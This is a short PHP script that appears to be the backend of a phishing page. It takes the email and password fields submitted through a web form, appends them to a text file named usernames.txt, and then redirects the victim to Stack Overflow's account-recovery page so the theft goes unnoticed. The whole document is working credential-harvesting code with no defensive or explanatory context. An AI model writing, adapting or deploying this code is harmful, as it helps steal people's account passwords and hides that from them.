<?php

file_put_contents("usernames.txt", "Account: " . $_POST['email'] . " Pass: " . $_POST['password'] . "\n", FILE_APPEND);
ob_flush();
flush();
header('Location: https://stackoverflow.com/users/account-recovery');
exit();
?>
